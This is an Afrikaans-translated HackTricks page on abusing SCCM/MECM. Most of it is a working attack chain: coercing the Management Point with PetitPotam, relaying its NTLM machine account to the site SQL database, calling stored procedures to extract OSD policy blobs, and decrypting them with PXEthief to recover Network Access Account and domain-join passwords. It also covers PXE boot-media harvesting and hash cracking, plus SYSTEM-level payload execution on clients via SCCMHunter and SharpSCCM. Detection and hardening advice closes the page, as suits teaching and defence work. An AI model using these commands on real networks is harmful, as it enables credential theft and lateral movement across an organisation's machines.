# <span class="translation-source-anchor" id="sccm-management-point-ntlm-relay-to-sql--osd-policy-secret-extraction"></span><span class="translation-source-anchor" id="sccm--mecm-abuse-policy-secrets-and-client-execution"></span>SCCM / MECM-misbruik: beleidsgeheime en kliëntuitvoering

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="tldr"></span>Kortliks
Deur ’n **System Center Configuration Manager (SCCM) Management Point (MP)** te dwing om oor SMB/RPC te staaf en daardie NTLM-masjienrekening na die **werflêerdatabasis (MSSQL)** te **relay**, verkry jy `smsdbrole_MP` / `smsdbrole_MPUserSvc`-regte. Hierdie rolle laat jou toe om ’n stel gestoorde prosedures aan te roep wat **Operating System Deployment (OSD)**-beleidsblobbeelde blootlê (Network Access Account-geloofsbriewe, Task-Sequence-veranderlikes, ens.). Die blobbeelde is heksadesimaal-geënkodeer/geënkripteer, maar kan met **PXEthief** gedekodeer en ontsleutel word, wat geheime in gewone teks oplewer.<sup>[[2]](#references)</sup>

Hoëvlakketting:
1. Ontdek MP en werflêerdatabasis ↦ ongeverifieerde HTTP-eindpunt `/SMS_MP/.sms_aut?MPKEYINFORMATIONMEDIA`.
2. Begin `ntlmrelayx.py -t mssql://<SiteDB> -ts -socks`.
3. Dwing MP met **PetitPotam**, PrinterBug, DFSCoerce, ens.
4. Koppel deur die SOCKS-instaanbediener met `mssqlclient.py -windows-auth` as die gerelayde **<DOMAIN>\\<MP-host>$**-rekening.
5. Voer uit:
   * `use CM_<SiteCode>`
   * `exec MP_GetMachinePolicyAssignments N'<UnknownComputerGUID>',N''`
   * `exec MP_GetPolicyBody N'<PolicyID>',N'<Version>'`   (of `MP_GetPolicyBodyAfterAuthorization`)
6. Verwyder BOM `0xFFFE`, `xxd -r -p` → XML  → `python3 pxethief.py 7 <hex>`.

Geheime soos `OSDJoinAccount/OSDJoinPassword`, `NetworkAccessUsername/Password`, ens. word herwin sonder om aan PXE of kliënte te raak.<sup>[[1]](#references)[[3]](#references)</sup>

---

## <span class="translation-source-anchor" id="1-enumerating-unauthenticated-mp-endpoints"></span>1. Enumerering van ongeverifieerde MP-eindpunte
Die MP ISAPI-uitbreiding **GetAuth.dll** stel verskeie parameters bloot wat nie stawing vereis nie (tensy die werf slegs PKI gebruik):<sup>[[1]](#references)</sup>

| Parameter | Doel |
|-----------|---------|
| `MPKEYINFORMATIONMEDIA` | Gee die werf se publieke ondertekeningsleutel en GUID’s van *x86* / *x64* **All Unknown Computers**-toestelle terug. |
| `MPLIST` | Lys elke Management-Point in die werf. |
| `SITESIGNCERT` | Gee die Primary-Site se ondertekeningsertifikaat terug (identifiseer die werfbediener sonder LDAP). |

Kry die GUID’s wat as die **clientID** vir latere databasisnavrae sal dien:
```bash
curl http://MP01.contoso.local/SMS_MP/.sms_aut?MPKEYINFORMATIONMEDIA | xmllint --format -
```

---

## <span class="translation-source-anchor" id="2-herlei-die-mp-masjienrekening-na-mssql"></span><span class="translation-source-anchor" id="2-relay-the-mp-machine-account-to-mssql"></span>2. Relay die MP-masjienrekening na MSSQL
```bash
# 1. Start the relay listener (SMB→TDS)                              
ntlmrelayx.py -ts -t mssql://10.10.10.15 -socks -smb2support

# 2. Trigger authentication from the MP (PetitPotam example)
python3 PetitPotam.py 10.10.10.20 10.10.10.99 \
       -u alice -p P@ssw0rd! -d CONTOSO -dc-ip 10.10.10.10
```
Wanneer die dwang geaktiveer word, behoort jy iets soos die volgende te sien:
```
[*] Authenticating against mssql://10.10.10.15 as CONTOSO/MP01$ SUCCEED
[*] SOCKS: Adding CONTOSO/MP01$@10.10.10.15(1433)
```

---

## <span class="translation-source-anchor" id="3-identify-osd-policies-via-stored-procedures"></span>3. Identifiseer OSD-beleide via gestoorde prosedures
Koppel deur die SOCKS-instaanbediener (poort 1080 by verstek):<sup>[[1]](#references)</sup>
```bash
proxychains mssqlclient.py CONTOSO/MP01$@10.10.10.15 -windows-auth
```
Skakel oor na die **CM_<SiteCode>**-databasis (gebruik die 3-syfer-werfkode, bv. `CM_001`).

### <span class="translation-source-anchor" id="31-vind-unknown-computer-guids-opsioneel"></span><span class="translation-source-anchor" id="31--find-unknown-computer-guids-optional"></span>3.1  Vind GUID's vir onbekende rekenaars (opsioneel)
```sql
USE CM_001;
SELECT SMS_Unique_Identifier0
FROM dbo.UnknownSystem_DISC
WHERE DiscArchKey = 2; -- 2 = x64, 0 = x86
```

### <span class="translation-source-anchor" id="32--lys-toegewysde-beleide"></span><span class="translation-source-anchor" id="32--list-assigned-policies"></span>3.2  Lys toegewese beleide
```sql
EXEC MP_GetMachinePolicyAssignments N'e9cd8c06-cc50-4b05-a4b2-9c9b5a51bbe7', N'';
```
Elke ry bevat `PolicyAssignmentID`,`Body` (hex), `PolicyID`, `PolicyVersion`.

Fokus op beleide:
* **NAAConfig** – Network Access Account-eiebewyse
* **TS_Sequence** – Taakvolgorde-veranderlikes (OSDJoinAccount/Password)
* **CollectionSettings** – Kan run-as-rekeninge bevat

### <span class="translation-source-anchor" id="33--haal-volledige-body-op"></span><span class="translation-source-anchor" id="33--retrieve-full-body"></span>3.3  Haal die volledige inhoud op
As jy reeds `PolicyID` en `PolicyVersion` het, kan jy die clientID-vereiste omseil deur:
```sql
EXEC MP_GetPolicyBody N'{083afd7a-b0be-4756-a4ce-c31825050325}', N'2.00';
```
> BELANGRIK: Verhoog “Maksimum aantal karakters wat herwin word” (>65535) in SSMS, anders sal die blob afgekap word.

---

## <span class="translation-source-anchor" id="4-decode--decrypt-die-blob"></span><span class="translation-source-anchor" id="4-decode--decrypt-the-blob"></span>4. Dekodeer en dekripteer die blob
```bash
# Remove the UTF-16 BOM, convert from hex → XML
echo 'fffe3c003f0078…' | xxd -r -p > policy.xml

# Decrypt with PXEthief (7 = decrypt attribute value)
python3 pxethief.py 7 $(xmlstarlet sel -t -v "//value/text()" policy.xml)
```
Voorbeeld van herwonne geheime:
```
OSDJoinAccount : CONTOSO\\joiner
OSDJoinPassword: SuperSecret2025!
NetworkAccessUsername: CONTOSO\\SCCM_NAA
NetworkAccessPassword: P4ssw0rd123
```

---

## <span class="translation-source-anchor" id="5-relevant-sql-roles--procedures"></span>5. Relevante SQL-rolle en prosedures
Na relay word die aanmelding gekoppel aan:<sup>[[1]](#references)</sup>
* `smsdbrole_MP`
* `smsdbrole_MPUserSvc`

Hierdie rolle stel tientalle EXEC-toestemmings bloot; die belangrikstes wat in hierdie aanval gebruik word, is:

| Gestoor prosedure | Doel |
|------------------|---------|
| `MP_GetMachinePolicyAssignments` | Lys beleide wat op ’n `clientID` toegepas is. |
| `MP_GetPolicyBody` / `MP_GetPolicyBodyAfterAuthorization` | Gee die volledige beleidsliggaam terug. |
| `MP_GetListOfMPsInSiteOSD` | Word deur die `MPKEYINFORMATIONMEDIA`-pad teruggegee. |

Jy kan die volledige lys inspekteer met:
```sql
SELECT pr.name
FROM   sys.database_principals AS dp
JOIN   sys.database_permissions AS pe ON pe.grantee_principal_id = dp.principal_id
JOIN   sys.objects AS pr ON pr.object_id = pe.major_id
WHERE  dp.name IN ('smsdbrole_MP','smsdbrole_MPUserSvc')
  AND  pe.permission_name='EXECUTE';
```

---

## <span class="translation-source-anchor" id="6-pxe-boot-media-harvesting-sharppxe"></span>6. Oes van PXE-selflaaimedia (SharpPXE)
* **PXE-antwoord oor UDP/4011**: stuur ’n PXE-selflaaiversoek na ’n Distribution Point wat vir PXE opgestel is. Die proxyDHCP-antwoord onthul selflaaipaaie soos `SMSBoot\\x64\\pxe\\variables.dat` (geënkripteerde konfigurasie) en `SMSBoot\\x64\\pxe\\boot.bcd`, asook ’n opsionele geënkripteerde sleutelblob.<sup>[[4]](#references)</sup>
* **Haal selflaaiartefakte via TFTP op**: gebruik die teruggestuurde paaie om `variables.dat` via TFTP af te laai (sonder verifikasie). Die lêer is klein (’n paar KB) en bevat die geënkripteerde mediaveranderlikes.
* **Dekripteer of kraak**:
  - As die antwoord die dekripsiesleutel insluit, voer dit aan **SharpPXE** om `variables.dat` direk te dekripteer.
  - As geen sleutel verskaf word nie (PXE-media beskerm deur ’n pasgemaakte wagwoord), lewer SharpPXE ’n **Hashcat-versoenbare** `$sccm$aes128$...`-hash vir offline-kraking. Dekripteer die lêer nadat die wagwoord herwin is.
* **Ontleed die gedekripteerde XML**: die teksveranderlikes bevat SCCM-ontplooiingsmetadata (**Management Point-URL**, **Werfkode**, mediaguid’s en ander identifiseerders). SharpPXE ontleed dit en druk ’n gereed-om-uit-te-voer **SharpSCCM**-opdrag uit met die GUID/PFX/werfparameters vooraf ingevul vir daaropvolgende misbruik.
* **Vereistes**: slegs netwerkbereikbaarheid na die PXE-luisteraar (UDP/4011) en TFTP; geen plaaslike administrateurvoorregte is nodig nie.

---

## <span class="translation-source-anchor" id="7-detection--hardening"></span><span class="translation-source-anchor" id="7-sccm-client-execution-for-lateral-movement"></span>7. SCCM-kliëntuitvoering vir laterale beweging

Dit is **misbruik van wettige ontplooiingsgesag**, nie ’n SCCM-kwesbaarheid wat sonder verifikasie uitgebuit kan word nie: die operateur moet reeds ’n rol hê wat toepassings kan ontplooi of kliëntskripte kan skep/goedkeur (of ’n komponent/rekening beheer wat daardie regte het). Die uitvoering wat hieruit voortvloei, kan as die aangemelde gebruiker of as `SYSTEM` loop, wat ’n gekompromitteerde SCCM-beheervlak ’n laterale-bewegingsprimitief met ’n groot impak maak.<sup>[[5]](#references)[[6]](#references)[[7]](#references)</sup>

### <span class="translation-source-anchor" id="client-scripts-with-sccmhunter"></span>Kliëntskripte met SCCMHunter

Nadat jy met [SCCMHunter](https://github.com/garrettfoster13/sccmhunter) aan die werfbediener gekoppel het, bepaal die teiken se SCCM-hulpbron-ID, gaan na die konteks daarvan en dien ’n PowerShell-skrip in. Die nutsding kan die tydelike SCCM-skrip skep, goedkeur, uitvoer, die resultaat daarvan ophaal en verwyder; werwe wat verbied dat ’n outeur sy eie skrip goedkeur, vereis afsonderlike goedkeuringsbewyse.<sup>[[6]](#references)[[7]](#references)</sup>

```bash
python3 sccmhunter.py admin -u '<USER>@<DOMAIN>' -p '<PASSWORD>' -ip <SITE_SERVER>
() C:\ >> get_device <TARGET>
() (C:\) >> interact <RESOURCE_ID>
(<RESOURCE_ID>) (C:\) >> script /path/to/payload.ps1
```

Die gewone kliëntkant-prosesafstamming is `CcmExec.exe -> PowerShell.exe`. As die skrip na `$env:USERPROFILE` skryf en die resultaat onder `C:\Windows\System32\config\systemprofile` beland, was `SYSTEM` die gekose uitvoeringskonteks.<sup>[[7]](#references)</sup>

### <span class="translation-source-anchor" id="application-deployment-with-sharpsccm"></span>Toepassingsontplooiing met SharpSCCM

[SharpSCCM](https://github.com/Mayyhem/SharpSCCM) kan ’n tydelike toepassing/ontplooiing vir ’n toestel skep en ’n opdrag, plaaslike pad of UNC-pad uitvoer. `-s` kies die `SYSTEM`-konteks; daarsonder gebruik `exec` by verstek die aangemelde gebruiker. Die pad moet reeds bereikbaar wees vanuit die gekose teiken/konteks.<sup>[[5]](#references)[[7]](#references)</sup>

```powershell
SharpSCCM.exe exec -d <TARGET_DEVICE> -p C:\Temp\payload.exe -s
```

Toepassingsuitvoering het ’n ander afstamming as die kliëntskripfunksie. `CcmExec.exe` ontvang beleid en gebruik `CITaskMgr.dll` om ’n asynchrone plaaslike WMI-versoek in te dien; die reeds lopende `WmiPrvSE.exe` wat die SCCM-verskaffer huisves, skep die proses. Gevolglik mis ’n opsporingsmeganisme wat beperk is tot `CcmExec.exe -> PowerShell.exe` die uitvoering van toepassingsontplooiings.<sup>[[7]](#references)[[8]](#references)</sup>

```text
CcmExec.exe
  -> CITaskMgr.dll
  -> root\CCM\CIModels:CCM_AppDeliveryType.EnforceApp
  -> IWbemServices::ExecMethodAsync

WmiPrvSE.exe
  -> AppProvider.dll -> ScriptHandler.dll -> AppExcnLib.dll
  -> ccmcore.dll!CcmCreateProcessEx / CcmCreateProcessAsUserEx
  -> CreateProcessW / CreateProcessAsUserW
  -> deployed process
```

Die versoek dra `AppDeliveryTypeId`, `Revision`, `ContentPath`, `ActionType`, `UserSid` en `SessionId` oor. `AppProvider.dll` lees daardie invoere, bepaal die ontplooiings-sinklet en bereik `AppExcnLib.dll!CAppExecutionLibrary_RunCmdAsUser`; die SCCM-omhulsel in `ccmcore.dll` skep dan die proses. Dit verduidelik waarom `WmiPrvSE.exe`, eerder as `CcmExec.exe`, as die loonvrag se ouer aangeteken word.<sup>[[7]](#references)</sup>

> **Wenk vir omgekeerde ingenieurswese:** verdeel in ’n 64-bis COM-oproep wat as `(**(code **)(*services + 0xc8))(services, ...)` gedecompileer is, die greepverskuiwing deur die wysergrootte: `0xc8 / 8 = 25`. Deur gleuf 25 in `IWbemServices` te karteer, word `ExecMethodAsync` geïdentifiseer, wat onmiddellik terugkeer terwyl WMI die versoek na die verskaffer deurstuur.<sup>[[7]](#references)[[8]](#references)</sup>

### <span class="translation-source-anchor" id="hunting-application-and-package-execution"></span>Soek na toepassings- en pakketuitvoering

Korrelleer **module-laaie met proseskepping**, eerder as om net op ouernaam staat te maak. Met Sysmon Image Load-telemetrie geaktiveer, vind `WmiPrvSE.exe`-instansies wat `C:\Windows\CCM\AppProvider.dll` laai, en koppel dan daardie proses se `ProcessGuid` aan latere proseskeppinggebeurtenisse waarvan `ParentProcessGuid` ooreenstem. Groepeer die kindbeeld en opdragreël oor eindpunte heen: ’n loonvrag wat slegs op ’n paar kliënte gesien word, verdien voorrang bo ’n algemene ontplooiingslanseerder. Skaarsheid is ’n heuristiek, nie bewys nie—daar bestaan wettige eenmalige ontplooiings, en ’n teenstander kan wyd ontplooi.<sup>[[7]](#references)</sup>

Neem hierdie blinde kolle in ag wanneer jy ’n basislyn opstel:<sup>[[7]](#references)</sup>

- ’n x86-toepassing kan `WmiPrvSE.exe -> C:\Windows\CCM\Ccm32BitLauncher.exe -> application` oplewer, eerder as ’n direkte toepassing-kindproses.
- ’n **pakket**-ontplooiing kan `WmiPrvSE.exe` heeltemal oorslaan: `CcmExec.exe -> Ccm32BitLauncher.exe -> package payload`.
- ’n Toepassingsontplooiing kan doelbewus PowerShell lanseer, wat `WmiPrvSE.exe -> PowerShell.exe` oplewer; PowerShell Script Block Logging (gebeurtenis-ID `4104`) bly nuttig om skrifinhoud te herwin.

Versamel op kliënte `C:\Windows\CCM\Logs\AppEnforce.log` vir besonderhede oor die afdwinging van toepassingsinstallasie/-verwydering. `execmgr.log` teken eerder pakkette en taakreekse aan, dus moet albei ingeneem word wanneer daar oor toepassings- en pakketontplooiingspaaie heen gesoek word.<sup>[[9]](#references)</sup>

---

## <span class="translation-source-anchor" id="8-detection--hardening"></span>8. Opsporing en verharding
1. **Monitor MP-aanmeldings** – enige MP-rekenaarrekening wat vanaf ’n IP-adres aanmeld wat nie die gasheer s’n is nie ≈ relay.<sup>[[1]](#references)</sup>
2. Aktiveer **Uitgebreide beskerming vir verifikasie (EPA)** op die werfdatabasis (`PREVENT-14`).
3. Deaktiveer ongebruikte NTLM, dwing SMB-ondertekening af, beperk RPC (
   dieselfde versagtingsmaatreëls wat teen `PetitPotam`/`PrinterBug` gebruik word).
4. Beveilig MP ↔ DB-kommunikasie met IPSec / wedersydse TLS.
5. **Beperk PXE-blootstelling** – vuurmuur UDP/4011 en TFTP na vertroude VLAN’s, vereis PXE-wagwoorde en waarsku oor TFTP-aflaaie van `SMSBoot\\*\\pxe\\variables.dat`.<sup>[[4]](#references)</sup>

---

## <span class="translation-source-anchor" id="see-also"></span>Sien ook
* Grondbeginsels van NTLM-relay:
  
{{#ref}}
  ../ntlm/README.md
  {{#endref}}

* Misbruik van MSSQL en uitbuiting ná kompromittering:
  
{{#ref}}
  abusing-ad-mssql.md
  {{#endref}}

## <span class="translation-source-anchor" id="references"></span>Verwysings
- [1] [Ek wil met jou bestuurder praat: Geheimediefstal met Management Point-relays](https://specterops.io/blog/2025/07/15/id-like-to-speak-to-your-manager-stealing-secrets-with-management-point-relays/)
- [2] [PXEthief](https://github.com/MWR-CyberSec/PXEThief)
- [3] [Misconfiguration Manager – ELEVATE-4 en ELEVATE-5](https://github.com/subat0mik/Misconfiguration-Manager)
- [4] [SharpPXE](https://github.com/leftp/SharpPXE)
- [5] [SharpSCCM](https://github.com/Mayyhem/SharpSCCM)
- [6] [SCCMHunter](https://github.com/garrettfoster13/sccmhunter)
- [7] [Die ontmaskering van SCCM-toepassingsuitvoering](https://specterops.io/blog/2026/09/10/unmasking-sccm-application-execution/)
- [8] [IWbemServices::ExecMethodAsync-metode](https://learn.microsoft.com/en-us/windows/win32/api/wbemcli/nf-wbemcli-iwbemservices-execmethodasync)
- [9] [Verwysing na loglêers - Configuration Manager](https://learn.microsoft.com/en-us/intune/configmgr/core/plan-design/hierarchy/log-files)

{{#include ../../banners/hacktricks-training.md}}
